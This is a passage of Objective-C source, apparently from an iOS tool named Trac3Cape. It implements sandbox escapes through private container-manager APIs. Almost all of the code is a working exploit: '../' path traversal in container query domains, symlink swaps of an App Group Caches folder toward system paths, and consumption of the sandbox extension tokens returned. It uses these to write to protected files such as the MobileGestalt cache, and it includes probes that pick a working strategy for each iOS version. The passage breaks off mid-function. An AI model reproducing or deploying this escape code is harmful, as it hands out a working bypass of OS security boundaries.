#import "BQCore.h"
#import "BQUI.h"
#import "VTRecovery.h"
#import "VTDiagnostics.h"
#import "VTPacks.h"
#import "VTAccessManager.h"
#import "VTLaunchJournal.h"
#import <dlfcn.h>
#import <zlib.h>
#import <CoreFoundation/CoreFoundation.h>
#import <sys/stat.h>
#import <sys/mount.h>
#import <sys/fsgetpath.h>
#import <dirent.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdlib.h>
#import <objc/message.h>
#import <WebKit/WebKit.h>

NSString * const BQErrorDomain = @"BQErrorDomain";

static NSString * const kMGGroup = @"systemgroup.com.apple.mobilegestaltcache";
static NSString * const kMGCaches = @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches";
static NSString * const kPBCollections = @"com.apple.WallpaperKit.CollectionsPoster";
static NSString * const kPBCollectionsModern = @"com.apple.Posters.CollectionsPosterApp";
static NSString * const kPBMercury = @"com.apple.MercuryPoster";
static NSString * const kPBPhotos = @"com.apple.PhotosUIPrivate.PhotosPosterProvider";
static NSString * const kPBExtVersion = @"61";
static BOOL bq_write_data(NSString *path, NSData *data, NSString **err);

// ---------------------------------------------------------------- logging ---
static int gTraversalState; // 0 unknown, 1 works, -1 unsupported
static dispatch_queue_t gWorkQueue;
static NSString *gLastEscapeMethod;
static BOOL gActiveGroupSymlink;
static BOOL bq_prefers_class7(void);
static BOOL bq_method_matches(NSString *method) {
    NSString *preferred = [[NSUserDefaults standardUserDefaults] stringForKey:@"Trac3CapeEscapeMethod"];
    // iOS 27.2+ requires class 7; an older persisted choice must not disable it.
    if (bq_prefers_class7() && [method isEqualToString:@"class7-app-group"]) return YES;
    return !preferred.length || [preferred isEqualToString:method];
}
static BOOL bq_uses_modern_posters(void) {
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    return os.majorVersion > 26 || (os.majorVersion == 26 && os.minorVersion >= 4);
}

static BOOL bq_prefers_class7(void) {
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    return os.majorVersion > 27 || (os.majorVersion == 27 && os.minorVersion >= 2);
}
static NSString *bq_pb_provider_for_folder(NSString *folder) {
    NSString *lower = folder.lowercaseString;
    if ([lower containsString:@"mercuryposter"]) return kPBMercury;
    if ([lower containsString:@"photosposter"] || [lower containsString:@"video-descriptor"]) return kPBPhotos;
    if ([lower containsString:@"wallpaperkit"]) return bq_uses_modern_posters() ? kPBCollectionsModern : kPBCollections;
    return bq_uses_modern_posters() ? kPBCollectionsModern : kPBCollections;
}
static NSString *bq_pb_store_version(NSString *container) {
    NSString *link = nil;
    int64_t h = BQEscape(container, &link);
    if (h < 0 || !link.length) return kPBExtVersion;
    NSString *root = [link stringByAppendingPathComponent:@"Library/Application Support/PRBPosterExtensionDataStore"];
    NSArray *names = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:root error:nil];
    NSString *best = nil;
    for (NSString *name in names) {
        if (!name.length) continue;
        NSScanner *scanner = [NSScanner scannerWithString:name];
        NSInteger value = 0;
        if ([scanner scanInteger:&value] && scanner.isAtEnd && value > 0 && (!best || value > best.integerValue)) best = name;
    }
    BQEndEscape(h);
    return best ?: kPBExtVersion;
}

NSString *BQLogPath(void) {
    const char *path = VTJournalPath();
    return path && *path ? [NSString stringWithUTF8String:path] : [BQDocuments() stringByAppendingPathComponent:@"Trac3Cape-log-unavailable.txt"];
}

void BQLog(NSString *fmt, ...) {
    va_list arguments; va_start(arguments, fmt);
    @try {
        NSString *message = [[NSString alloc] initWithFormat:fmt arguments:arguments];
        VTJournalWrite(message.UTF8String);
    } @catch (__unused NSException *exception) { VTJournalWrite("Log formatting exception"); }
    @finally { va_end(arguments); }
}

NSString *BQDocuments(void) {
    return [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
}

NSString *BQGroupID(void) {
    [VTAccessManager.shared prepare];
    return VTAccessManager.shared.groupIdentifier;
}

NSString *BQGroupRoot(void) {
    [VTAccessManager.shared prepare];
    return VTAccessManager.shared.workingURL.path;
}

dispatch_queue_t BQWorkQueue(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gWorkQueue = dispatch_queue_create("com.bqtool.work", DISPATCH_QUEUE_SERIAL);
    });
    return gWorkQueue;
}

// --------------------------------------------------------------- MCM API ---
typedef void *BQXPCObject;
typedef BQXPCObject (*xpc_string_create_fn)(const char *);
typedef void (*xpc_release_fn)(BQXPCObject);
typedef void *(*fn_create)(void);
typedef void (*fn_set_u64)(void *, uint64_t);
typedef void (*fn_set_obj)(void *, BQXPCObject);
typedef void (*fn_set_cstr)(void *, const char *);
typedef void *(*fn_get_one)(void *);
typedef char *(*fn_copy_str)(void *);
typedef const char *(*fn_get_path)(void *);
typedef void (*fn_free)(void *);
typedef int64_t (*fn_consume)(const char *);
typedef int (*fn_release)(int64_t);
typedef void *(*fn_err)(void *);
typedef const char *(*fn_err_msg)(void *);
typedef int (*fn_err_int)(void *);

typedef struct {
    void *h;
    fn_create create;
    fn_set_u64 set_class;
    fn_set_obj set_ids;
    fn_set_obj set_group_ids;
    fn_set_u64 set_flags;
    fn_set_u64 set_part;
    fn_set_cstr set_domain;
    fn_get_one get_one;
    fn_copy_str copy_token;
    fn_get_path get_path;
    fn_free query_free;
    fn_consume consume;
    fn_release release;
    fn_err last_error;
    fn_err_msg err_message;
    fn_err_int err_posix;
} mcm_t;

static mcm_t g;
static BOOL gMCMFaulted;
static xpc_string_create_fn p_xpc_string_create;
static xpc_release_fn p_xpc_release;

static void *bq_sym(void *h, const char *a, const char *b) {
    if (!h) return NULL;
    void *p = dlsym(h, a);
    if (!p && b) p = dlsym(h, b);
    return p;
}

static void bq_load_mcm(void) {
    if (![VTAccessManager.shared allowPrivateOperations:NULL]) return;
    if (g.h) return;
    memset(&g, 0, sizeof(g));
    g.h = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!g.h) {
        BQLog(@"dlopen MCM failed: %s", dlerror());
        return;
    }
    g.create = (fn_create)bq_sym(g.h, "container_query_create", NULL);
    g.set_class = (fn_set_u64)bq_sym(g.h, "container_query_set_class", NULL);
    g.set_ids = (fn_set_obj)bq_sym(g.h, "container_query_set_identifiers", NULL);
    g.set_group_ids = (fn_set_obj)bq_sym(g.h, "container_query_set_group_identifiers", NULL);
    g.set_flags = (fn_set_u64)bq_sym(g.h, "container_query_operation_set_flags", "container_query_set_flags");
    g.set_part = (fn_set_u64)bq_sym(g.h, "container_query_operation_set_part", "container_query_set_part");
    g.set_domain = (fn_set_cstr)bq_sym(g.h, "container_query_operation_set_part_domain", "container_query_set_part_domain");
    g.get_one = (fn_get_one)bq_sym(g.h, "container_query_get_single_result", NULL);
    g.copy_token = (fn_copy_str)bq_sym(g.h, "container_copy_sandbox_token", NULL);
    g.get_path = (fn_get_path)bq_sym(g.h, "container_object_get_path", NULL);
    g.query_free = (fn_free)bq_sym(g.h, "container_query_free", NULL);
    g.consume = (fn_consume)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    g.release = (fn_release)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    g.last_error = (fn_err)bq_sym(g.h, "container_query_get_last_error", NULL);
    g.err_message = (fn_err_msg)bq_sym(g.h, "container_error_get_message", NULL);
    g.err_posix = (fn_err_int)bq_sym(g.h, "container_error_get_posix_errno", NULL);
    p_xpc_string_create = (xpc_string_create_fn)dlsym(RTLD_DEFAULT, "xpc_string_create");
    p_xpc_release = (xpc_release_fn)dlsym(RTLD_DEFAULT, "xpc_release");
    BQLog(@"MCM loaded=%d create=%p get=%p token=%p consume=%p release=%p",
          g.h != NULL, g.create, g.get_one, g.copy_token, g.consume, g.release);
}

static BOOL bq_mcm_query_ready(void) {
    BOOL ready = [VTAccessManager.shared allowPrivateOperations:NULL] && !gMCMFaulted &&
           g.create && g.set_class && g.set_part && g.set_flags && g.get_one && g.get_path && g.query_free &&
           g.copy_token && g.consume && g.release && p_xpc_string_create && p_xpc_release &&
           (g.set_ids || g.set_group_ids);
    if (!ready) BQLog(@"bq_mcm_query_ready: unavailable; private operation skipped");
    return ready;
}

// NSException guards do not catch signals or a system kill. These functions are
// reached only after the entitlement gate, and never during UI startup.
static void bq_private_failure(NSString *name, NSException *exception) {
    gMCMFaulted = YES;
    BQLog(@"Private call %@ failed: %@; MCM disabled for this launch", name, exception.reason);
}
static void *bq_safe_create(void) {
    if (!g.create || gMCMFaulted) return NULL;
    @try { return g.create(); } @catch (NSException *e) { bq_private_failure(@"create", e); return NULL; }
}
static void bq_safe_u64(fn_set_u64 function, void *query, uint64_t value) {
    if (!function || !query || gMCMFaulted) return;
    @try { function(query, value); } @catch (NSException *e) { bq_private_failure(@"set integer/part", e); }
}
static void bq_safe_object(fn_set_obj function, void *query, BQXPCObject value) {
    if (!function || !query || !value || gMCMFaulted) return;
    @try { function(query, value); } @catch (NSException *e) { bq_private_failure(@"set identifier", e); }
}
static void bq_safe_domain(void *query, const char *value) {
    if (!g.set_domain || !query || !value || gMCMFaulted) return;
    @try { g.set_domain(query, value); } @catch (NSException *e) { bq_private_failure(@"set domain", e); }
}
static BQXPCObject bq_safe_xpc(const char *value) {
    if (!p_xpc_string_create || !value || gMCMFaulted) return NULL;
    @try {
        BQXPCObject object = p_xpc_string_create(value);
        if (!object) { gMCMFaulted = YES; BQLog(@"xpc_string_create returned NULL; query skipped"); }
        return object;
    } @catch (NSException *e) { bq_private_failure(@"xpc string", e); return NULL; }
}
static void bq_safe_xpc_release(BQXPCObject object) {
    if (!p_xpc_release || !object) return;
    @try { p_xpc_release(object); } @catch (NSException *e) { bq_private_failure(@"xpc release", e); }
}
static void *bq_safe_result(void *query) {
    if (!g.get_one || !query || gMCMFaulted) return NULL;
    @try {
        void *result = g.get_one(query);
        if (!result) BQLog(@"MCM returned NULL result; operation failed");
        return result;
    } @catch (NSException *e) { bq_private_failure(@"get result", e); return NULL; }
}
static const char *bq_safe_path(void *result) {
    if (!g.get_path || !result || gMCMFaulted) return NULL;
    @try { return g.get_path(result); } @catch (NSException *e) { bq_private_failure(@"get path", e); return NULL; }
}
static char *bq_safe_token(void *result) {
    if (!g.copy_token || !result || gMCMFaulted) return NULL;
    @try { return g.copy_token(result); } @catch (NSException *e) { bq_private_failure(@"copy token", e); return NULL; }
}
static int64_t bq_safe_consume(const char *token) {
    if (!g.consume || !token || gMCMFaulted) return -1;
    @try {
        int64_t handle = g.consume(token);
        if (handle < 0) BQLog(@"Sandbox token rejected: %lld", (long long)handle);
        return handle;
    } @catch (NSException *e) { bq_private_failure(@"consume token", e); return -1; }
}
static void bq_safe_release(int64_t handle) {
    if (!g.release || handle < 0) return;
    @try {
        if (g.release(handle) < 0) BQLog(@"Sandbox token release failed");
    } @catch (NSException *e) { bq_private_failure(@"release token", e); }
}
static void bq_safe_free(void *query) {
    if (!g.query_free || !query) return;
    @try { g.query_free(query); } @catch (NSException *e) { bq_private_failure(@"free query", e); }
}

static void bq_log_query_error(void *q, NSString *where) {
    if (!q || !g.last_error || gMCMFaulted) return;
    @try {
    void *e = g.last_error(q);
    if (!e) return;
    int posix = g.err_posix ? g.err_posix(e) : 0;
    const char *msg = g.err_message ? g.err_message(e) : NULL;
    BQLog(@"%@: last_error posix=%d msg=%s", where, posix, msg ? msg : "(null)");
    } @catch (NSException *e) { bq_private_failure(@"query error", e); }
}

// ---------------------------------------------------------- fs primitives ---
static void bq_recover(NSString *path, NSString *bak) {
    if (!path.length || !bak.length) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:bak]) return;
    [fm removeItemAtPath:path error:nil];
    NSError *e = nil;
    if (![fm moveItemAtPath:bak toPath:path error:&e]) {
        BQLog(@"recover %@ -> %@ failed: %@", bak, path, e);
    }
}

static BOOL bq_swap_path(NSString *path, NSString *target, NSString *bak) {
    if (!path.length || !target.length || !bak.length) return NO;
    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:bak]) {
        BQLog(@"swap refused: unrecovered original backup %@", bak);
        return NO;
    }
    if ([fm fileExistsAtPath:path]) {
        NSError *e = nil;
        if (![fm moveItemAtPath:path toPath:bak error:&e]) {
            BQLog(@"swap move %@ -> %@ failed: %@", path, bak, e);
            return NO;
        }
    }
    unlink(path.fileSystemRepresentation);
    errno = 0;
    int r = symlink(target.fileSystemRepresentation, path.fileSystemRepresentation);
    if (r != 0) {
        BQLog(@"symlink %@ -> %@ failed errno=%d (%s)", path, target, errno, strerror(errno));
        if ([fm fileExistsAtPath:bak]) [fm moveItemAtPath:bak toPath:path error:nil];
        return NO;
    }
    return YES;
}

static void bq_restore_path(NSString *path, NSString *bak) {
    if (!path.length || !bak.length) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:bak]) {
        [fm removeItemAtPath:path error:nil];
        NSError *e = nil;
        if (![fm moveItemAtPath:bak toPath:path error:&e]) {
            BQLog(@"restore %@ -> %@ failed: %@", bak, path, e);
        }
    } else {
        // fileExistsAtPath follows links, including dangling links, so check the
        // directory entry itself before replacing a probe-created symlink.
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
            [fm removeItemAtPath:path error:nil];
        }
        if (lstat(path.fileSystemRepresentation, &st) != 0 && errno == ENOENT) {
            [fm createDirectoryAtPath:path withIntermediateDirectories:YES attributes:nil error:nil];
        }
    }
}

// bad_query_list-style inode enumeration.
static char *bq_list(const char *path, int64_t max_inode) {
    struct statfs sfs;
    if (statfs(path, &sfs) != 0) return NULL;
    fsid_t fsid = sfs.f_fsid;
    size_t cap = 65536, length = 0, path_length = strlen(path);
    char *out = malloc(cap);
    if (!out) return NULL;
    out[0] = '\0';
    char buf[1200];
    for (uint64_t ino = 1; ino <= (uint64_t)max_inode; ino++) {
        ssize_t n = fsgetpath(buf, sizeof(buf), &fsid, ino);
        if (n <= 0) continue;
        const char *p = buf;
        if (strncmp(p, "/private/var/", 13) == 0) p += 8;
        if (strncmp(p, path, path_length) != 0 || p[path_length] != '/') continue;
        if (strchr(p + path_length + 1, '/')) continue;
        size_t need = strlen(p) + 2;
        if (length + need > cap) {
            cap *= 2;
            char *t = realloc(out, cap);
            if (!t) break;
            out = t;
        }
        length += snprintf(out + length, cap - length, "%s\n", p);
    }
    return out;
}

// ------------------------------------------------------------------ init ---
BOOL BQCoreInit(void) {
    if (![VTAccessManager.shared allowPrivateOperations:NULL]) return NO;
    static dispatch_once_t once;
    static BOOL ok = NO;
    dispatch_once(&once, ^{
        NSString *docs = BQDocuments();
        @try {
        [[NSFileManager defaultManager] createDirectoryAtPath:[docs stringByAppendingPathComponent:@"tendies"]
                                  withIntermediateDirectories:YES attributes:nil error:nil];
        [[NSFileManager defaultManager] createDirectoryAtPath:[docs stringByAppendingPathComponent:@"PosterBoard/Wallpapers"]
                                  withIntermediateDirectories:YES attributes:nil error:nil];
        BQLog(@"=== BQEscape start | iOS %@ | bundle %@ ===",
              [UIDevice currentDevice].systemVersion, [[NSBundle mainBundle] bundleIdentifier]);
        bq_load_mcm();
        NSString *gid = BQGroupID();
        NSString *root = BQGroupRoot();
        BQLog(@"app group: id=%@ root=%@", gid ?: @"(none)", root ?: @"(none)");
        ok = bq_mcm_query_ready();
        BQLog(@"core init ok=%d", ok);
        } @catch (NSException *exception) {
            bq_private_failure(@"MCM initialization", exception);
            ok = NO;
        }
    });
    return ok && !gMCMFaulted;
}

// ---------------------------------------------------------------- escape ---
static NSString *bq_dots(int n) {
    NSMutableArray *a = [NSMutableArray array];
    for (int i = 0; i < n; i++) [a addObject:@".."];
    return [a componentsJoinedByString:@"/"];
}

static int64_t bq_query_escape(uint64_t cls, NSString *ident, BOOL group,
                               uint64_t part, NSString *domain, uint64_t flags,
                               NSString *label, NSString **outPath) {
    if (!bq_mcm_query_ready() || !ident.length || (domain.length && !g.set_domain)) return -1;
    void *q = bq_safe_create();
    if (!q) return -2;
    bq_safe_u64(g.set_class, q, cls);
    BQXPCObject x = p_xpc_string_create ? bq_safe_xpc(ident.UTF8String) : NULL;
    if (group && g.set_group_ids) bq_safe_object(g.set_group_ids, q, x);
    else if (g.set_ids) bq_safe_object(g.set_ids, q, x);
    else if (g.set_group_ids) bq_safe_object(g.set_group_ids, q, x);
    if (g.set_part) bq_safe_u64(g.set_part, q, part);
    if (domain.length && g.set_domain) bq_safe_domain(q, domain.UTF8String);
    if (g.set_flags) bq_safe_u64(g.set_flags, q, flags);
    if (x && p_xpc_release) bq_safe_xpc_release(x);

    void *res = bq_safe_result(q);
    NSString *path = nil;
    if (res && g.get_path) {
        const char *cp = bq_safe_path(res);
        if (cp) path = [NSString stringWithUTF8String:cp];
    }
    char *tok = (res && g.copy_token) ? bq_safe_token(res) : NULL;
    int64_t h = (tok && g.consume) ? bq_safe_consume(tok) : -5;
    BQLog(@"strategy %@: cls=%llu ident=%@ part=%llu result=%p path=%@ token=%s consume=%lld",
          label, cls, ident, part, res, path ?: @"(null)", tok ? "YES" : "NO", (long long)h);
    if (!res) bq_log_query_error(q, label);
    if (tok) free(tok);
    bq_safe_free(q);
    if (h >= 0 && outPath) *outPath = path;
    return h;
}

static int64_t bq_escape_symlink(NSString *target, NSString **linkOut) {
    NSString *groot = BQGroupRoot();
    NSString *gid = BQGroupID();
    if (!groot.length || !gid.length) return -6;
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *lib = [groot stringByAppendingPathComponent:@"Library"];
    NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
    NSString *bak = [lib stringByAppendingPathComponent:@"Caches.bqtool"];
    [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:nil];
    bq_recover(lib, [groot stringByAppendingPathComponent:@"Library.bq_orig"]);
    bq_recover(caches, bak);
    if (![fm fileExistsAtPath:caches]) {
        [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    }
    if (!bq_swap_path(caches, target, bak)) {
        bq_restore_path(caches, bak);
        return -2;
    }
    // The directory entry is now owned by this escape attempt. Keep this set
    // through query failures so the outer exception path can restore it.
    gActiveGroupSymlink = YES;
    NSString *path = nil;
    // ContainerManager uses a different operation flag for App Group paths on
    // iOS 26. Keep the iOS 27 flag for other targets and for newer releases.
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    BOOL isIOS26AppGroup = os.majorVersion == 26 &&
        [target containsString:@"/var/mobile/Containers/Shared/AppGroup"];
    uint64_t flags = isIOS26AppGroup ? 0x800000000ULL : 0x8100000000ULL;
    BQLog(@"class7 operation flags=0x%llx os=%@ appGroupTarget=%d",
          (unsigned long long)flags, [UIDevice currentDevice].systemVersion, isIOS26AppGroup);
    int64_t h = bq_query_escape(7, gid, YES, 3, @"", flags, @"class7-symlink", &path);
    if (h >= 0) {
        if (linkOut) *linkOut = caches;
        return h;
    }
    bq_restore_path(caches, bak);
    gActiveGroupSymlink = NO;
    return h;
}

static NSLock *bq_lease_lock(void) {
    static NSLock *lock; static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static int64_t bq_escape_attempt(NSString *target, NSString **linkOut) {
    NSString *home = NSHomeDirectory().stringByStandardizingPath;
    NSString *local = target.stringByStandardizingPath;
    if ([local isEqual:home] || [local hasPrefix:[home stringByAppendingString:@"/"]]) {
        if (linkOut) *linkOut = target;
        return INT64_MAX; // Own sandbox needs neither MCM nor an App Group.
    }
    if (!BQCoreInit()) {
        BQLog(@"escape unavailable: MCM initialization did not succeed");
        return -8;
    }
    if (!target.length) return -1;
    bq_load_mcm();
    int64_t last = -1;

    // On iOS 27.2 and later the App Group class-7 route is the known working
    // path. Avoid noisy legacy probes first; older systems retain the fallback
    // order below. A manually selected legacy method still remains testable.
    if (!bq_prefers_class7() && bq_method_matches(@"class13-traversal") &&
        (gTraversalState >= 0 || [[[NSUserDefaults standardUserDefaults] stringForKey:@"Trac3CapeEscapeMethod"] isEqualToString:@"class13-traversal"]) &&
        target.isAbsolutePath) {
        NSString *dom = [bq_dots(12) stringByAppendingString:target];
        NSString *p = nil;
        int64_t h = bq_query_escape(13, kMGGroup, YES, 3, dom, 0x8100000000ULL,
                                    @"class13-traversal", &p);
        if (h >= 0) {
            gLastEscapeMethod = @"class13-traversal";
            gTraversalState = 1;
            if (linkOut) *linkOut = p ?: target;
            BQLog(@"escape: using class13 traversal -> %@", p ?: target);
            return h;
        }
        gTraversalState = -1;
        last = h;
    }

    // 2. App-group part-directory symlink (27.2).
    NSString *gid = BQGroupID();
    if (bq_method_matches(@"class7-app-group") && gid.length) {
        NSString *link = nil;
        int64_t h = bq_escape_symlink(target, &link);
        if (h >= 0) {
            gLastEscapeMethod = @"class7-app-group";
            if (linkOut) *linkOut = link;
            BQLog(@"escape: using class7 symlink");
            return h;
        }
        last = h;
    }

    // 3. Class 13 direct MobileGestalt query (some 27.0.x builds).
    if (!bq_prefers_class7() && bq_method_matches(@"class13-direct") && [target isEqualToString:kMGCaches]) {
        NSString *p = nil;
        int64_t h = bq_query_escape(13, kMGGroup, YES, 3, @"", 0x8100000000ULL,
                                    @"class13-direct", &p);
        if (h >= 0) {
            gLastEscapeMethod = @"class13-direct";
            if (linkOut) *linkOut = p ?: target;
            BQLog(@"escape: using class13 direct");
            return h;
        }
        last = h;
    }

    // 4. Class 12 geod part-domain traversal (older builds).
    if (!bq_prefers_class7() && bq_method_matches(@"class12-geod-traversal") && target.isAbsolutePath) {
        NSString *dom = [bq_dots(12) stringByAppendingString:target];
        NSString *p = nil;
        int64_t h = bq_query_escape(12, @"com.apple.geod", NO, 3, dom, 0x8100000000ULL,
                                    @"class12-geod-traversal", &p);
        if (h >= 0) {
            gLastEscapeMethod = @"class12-geod-traversal";
            if (linkOut) *linkOut = p ?: target;
            BQLog(@"escape: using class12 geod traversal");
            return h;
        }
        last = h;
    }

    BQLog(@"escape: all strategies failed (last=%lld) target=%@", (long long)last, target);
    return last;
}

int64_t BQEscape(NSString *target, NSString **linkOut) {
    [bq_lease_lock() lock];
    gLastEscapeMethod = nil;
    gActiveGroupSymlink = NO;
    int64_t handle = -1;
    @try { handle = bq_escape_attempt(target, linkOut); }
    @catch (NSException *exception) {
        BQLog(@"escape exception: %@", exception.reason);
        if (BQGroupID().length) {
            NSString *caches = [BQGroupRoot() stringByAppendingPathComponent:@"Library/Caches"];
            bq_restore_path(caches, [caches stringByAppendingString:@".bqtool"]);
        }
    }
    if (handle < 0) [bq_lease_lock() unlock];
    return handle;
}

NSString *BQActiveEscapeMethod(void) {
    return gLastEscapeMethod ?: @"none";
}

void BQSetPreferredEscapeMethod(NSString *method) {
    NSArray *allowed = @[@"class13-traversal", @"class7-app-group", @"class13-direct", @"class12-geod-traversal"];
    if (method.length && ![allowed containsObject:method]) return;
    if (method.length) [[NSUserDefaults standardUserDefaults] setObject:method forKey:@"Trac3CapeEscapeMethod"];
    else [[NSUserDefaults standardUserDefaults] removeObjectForKey:@"Trac3CapeEscapeMethod"];
    [[NSUserDefaults standardUserDefaults] synchronize];
}

NSArray<NSDictionary *> *BQDetectEscapeMethods(NSString **err) {
    NSString *permissionError = nil;
    if (![VTAccessManager.shared allowPrivateOperations:&permissionError]) {
        if (err) *err = permissionError ?: @"Private operations are unavailable for this signing.";
        return @[];
    }
    NSArray *identifiers = @[@"class13-traversal", @"class7-app-group", @"class13-direct", @"class12-geod-traversal"];
    NSString *saved = [[NSUserDefaults standardUserDefaults] stringForKey:@"Trac3CapeEscapeMethod"];
    NSMutableArray *available = [NSMutableArray array];
    NSString *lastError = nil;
    @try {
        for (NSString *identifier in identifiers) {
            // Legacy class-12/13 routes are patched on iOS 27.2+. Report them
            // as unsupported without performing a failing private query.
            if (bq_prefers_class7() && ![identifier isEqualToString:@"class7-app-group"]) {
                [available addObject:@{ @"id": identifier, @"name": identifier, @"available": @NO, @"reason": @"Эта стратегия отключена на iOS 27.2+: используется App Group class 7." }];
                continue;
            }
            BQSetPreferredEscapeMethod(identifier);
            NSString *probeError = nil;
            // Escape the directory, not the plist: class-7 redirects Caches to
            // the target itself, and a file target cannot contain a probe file.
            BOOL writable = BQCheckAccess(BQMobileGestaltPath().stringByDeletingLastPathComponent,
                                          YES, &probeError);
            if (writable) {
                [available addObject:@{ @"id": identifier, @"name": identifier, @"available": @YES, @"reason": @"Чтение и пробная запись пройдены." }];
            } else {
                NSString *reason = probeError ?: @"Целевой каталог не удалось открыть и записать.";
                lastError = reason;
                [available addObject:@{ @"id": identifier, @"name": identifier, @"available": @NO, @"reason": reason }];
                BQLog(@"method %@ failed real I/O: %@", identifier, reason);
            }
        }
    } @finally {
        if (bq_prefers_class7() && saved.length && ![saved isEqualToString:@"class7-app-group"]) {
            BQSetPreferredEscapeMethod(@"class7-app-group");
        } else if (saved.length && [identifiers containsObject:saved]) {
            BQSetPreferredEscapeMethod(saved);
        } else {
            BQSetPreferredEscapeMethod(nil);
        }
        gLastEscapeMethod = nil;
    }
    if (lastError.length && err) *err = lastError;
    return available;
}

void BQEndEscape(int64_t handle) {
    if (handle < 0) return;
    if (handle == INT64_MAX) { [bq_lease_lock() unlock]; return; }
    @try {
        if (g.release) bq_safe_release(handle);
        // Only the class-7 strategy changes the group directory. Other strategies
        // must leave the user's existing Caches entry untouched, but must still
        // release the shared lease below.
        if (gActiveGroupSymlink && BQGroupID().length) {
            NSString *groot = BQGroupRoot();
            NSString *lib = [groot stringByAppendingPathComponent:@"Library"];
            NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
            NSString *bak = [caches stringByAppendingString:@".bqtool"];
            bq_restore_path(caches, bak);
        }
    } @catch (NSException *exception) {
        BQLog(@"Escape cleanup failed: %@", exception.reason);
    } @finally {
        gActiveGroupSymlink = NO;
        [bq_lease_lock() unlock];
    }
}

static int bq_probe_base(NSString *base, uint64_t cls, NSString *ident, NSString *target, NSString *label) {
    if (!bq_mcm_query_ready()) return -8;
    if (!base.length || !ident.length) {
        BQLog(@"probe[%@]: missing base/identifier", label);
        return -1;
    }
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *lib = [base stringByAppendingPathComponent:@"Library"];
    NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
    NSString *bak = [lib stringByAppendingPathComponent:@"Caches.probe"];
    [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:nil];
    bq_recover(caches, bak);
    if (![fm fileExistsAtPath:caches]) {
        [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    }
    BQLog(@"probe[%@]: base=%@ target=%@", label, base, target);
    if (!bq_swap_path(caches, target, bak)) {
        bq_restore_path(caches, bak);
        return -2;
    }
    void *q = bq_safe_create();
    if (!q) { bq_restore_path(caches, bak); return -3; }
    bq_safe_u64(g.set_class, q, cls);
    BQXPCObject x = p_xpc_string_create ? bq_safe_xpc(ident.UTF8String) : NULL;
    if (cls == 7 && g.set_group_ids) bq_safe_object(g.set_group_ids, q, x);
    else if (g.set_ids) bq_safe_object(g.set_ids, q, x);
    else if (g.set_group_ids) bq_safe_object(g.set_group_ids, q, x);
    if (g.set_part) bq_safe_u64(g.set_part, q, 3);
    if (g.set_flags) bq_safe_u64(g.set_flags, q, 0x8100000000ULL);
    if (x && p_xpc_release) bq_safe_xpc_release(x);
    void *res = bq_safe_result(q);
    BQLog(@"probe[%@]: result=%p", label, res);
    if (!res) {
        bq_log_query_error(q, label);
        bq_safe_free(q);
        bq_restore_path(caches, bak);
        return -4;
    }
    char *tok = g.copy_token ? bq_safe_token(res) : NULL;
    int64_t h = (tok && g.consume) ? bq_safe_consume(tok) : -5;
    BQLog(@"probe[%@]: token=%s consume=%lld", label, tok ? "YES" : "NO", (long long)h);
    if (tok) free(tok);
    bq_safe_free(q);
    int rc = -6;
    if (h >= 0) {
        NSString *leaf = [NSString stringWithFormat:@".bqtool_probe_%d", getpid()];
        NSString *p = [caches stringByAppendingPathComponent:leaf];
        int fd = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
        if (fd >= 0) {
            ssize_t w = write(fd, "ok", 2);
            close(fd);
            unlink(p.fileSystemRepresentation);
            rc = (w == 2) ? 0 : -7;
            BQLog(@"probe[%@]: marker=%s", label, rc == 0 ? "OK" : "write-failed");
        } else {
            BQLog(@"probe[%@]: marker open failed errno=%d", label, errno);
            rc = -7;
        }
        bq_safe_release(h);
    }
    bq_restore_path(caches, bak);
    return rc;
}

NSDictionary *BQProbeEscapeClasses(NSString *target) {
    NSMutableDictionary *r = [NSMutableDictionary dictionary];
    NSString *bundle = [[NSBundle mainBundle] bundleIdentifier];
    NSString *gid = BQGroupID();
    NSString *groot = BQGroupRoot();
    r[@"bundle"] = bundle ?: @"(nil)";
    r[@"group_id"] = gid ?: @"(none)";
    r[@"group_root"] = groot ?: @"(none)";
    r[@"own_home"] = NSHomeDirectory() ?: @"(nil)";
    r[@"class7"] = @(bq_probe_base(groot, 7, gid, target, @"class7"));
    r[@"class2"] = @(bq_probe_base(NSHomeDirectory(), 2, bundle, target, @"class2"));
    BQLog(@"probe summary: %@", r);
    return r;
}

static char *bq_query_part_path(uint64_t cls, NSString *ident, uint64_t part, uint64_t flags) {
    if (!bq_mcm_query_ready() || !ident.length) return NULL;
    void *q = bq_safe_create();
    if (!q) return NULL;
    bq_safe_u64(g.set_class, q, cls);
    BQXPCObject x = p_xpc_string_create ? bq_safe_xpc(ident.UTF8String) : NULL;
    if (cls == 7 && g.set_group_ids) bq_safe_object(g.set_group_ids, q, x);
    else if (g.set_ids) bq_safe_object(g.set_ids, q, x);
